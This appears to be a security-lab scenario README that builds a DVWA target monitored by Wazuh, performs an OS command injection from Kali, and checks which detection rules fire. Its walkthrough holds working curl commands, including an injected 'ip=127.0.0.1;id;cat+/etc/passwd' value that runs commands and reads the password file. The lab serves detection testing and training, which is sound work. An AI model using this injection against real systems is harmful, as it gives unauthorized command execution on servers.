# Scenario 07: OS Command Injection (DVWA)

**MITRE ATT&CK technique:** T1059.004 - Unix Shell / T1190 - Exploit Public-Facing Application
**Target:** DVWA (`vulnerables/web-dvwa`), Command Injection module, security level: low
**Difficulty:** beginner

## Setup

```bash
cd scenarios/07-dvwa-cmd-injection
vagrant up
ANSIBLE_HOST_KEY_CHECKING=False ansible-playbook -i inventory.ini ../../ansible/wazuh-agent.yml \
  -e wazuh_manager_ip=192.168.56.5
```

Wire DVWA's Apache log and install [wazuh-rules/cmd-injection.xml](../../wazuh-rules/cmd-injection.xml) on `wazuh-manager`:

```bash
vagrant ssh dvwa-cmdi-host -c "
sudo sed -i 's|</ossec_config>|  <localfile>\n    <log_format>apache</log_format>\n    <location>/var/log/dvwa-apache/access.log</location>\n  </localfile>\n</ossec_config>|' /var/ossec/etc/ossec.conf
sudo systemctl restart wazuh-agent
"
```

Initialize DVWA in your browser (`http://192.168.56.26`, `admin` / `password` -> **Create / Reset Database** -> set **DVWA Security** to **Low**).

## Attack walkthrough (from Kali)

1. **Extract `PHPSESSID` in Kali:**
   ```bash
   TOKEN=$(curl -s -c /tmp/dvwa.cookies http://192.168.56.26/login.php | grep -oP "user_token' value='\K[^']+")
   curl -s -b /tmp/dvwa.cookies -c /tmp/dvwa.cookies -L -d "username=admin&password=password&Login=Login&user_token=${TOKEN}" http://192.168.56.26/login.php > /dev/null
   PHPSESSID=$(grep PHPSESSID /tmp/dvwa.cookies | awk '{print $7}')
   ```

2. **Inject `; id` into the ping form (`POST /vulnerabilities/exec/`):**
   ```bash
   curl -s -b "PHPSESSID=${PHPSESSID}; security=low" \
     -d "ip=127.0.0.1;id;cat+/etc/passwd&Submit=Submit" \
     http://192.168.56.26/vulnerabilities/exec/ | grep -o "uid=[0-9]*(www-data)"
   ```
   **Expected output:** `uid=33(www-data)`

## What Wazuh should show

- Apache logs the `/vulnerabilities/exec/` request and Wazuh rules **31104** / **100500** (in [wazuh-rules/cmd-injection.xml](../../wazuh-rules/cmd-injection.xml), level 12, MITRE `T1059.004`) fire for `agent.name: dvwa-cmdi-target`.

## Cleanup

```bash
vagrant destroy -f
```
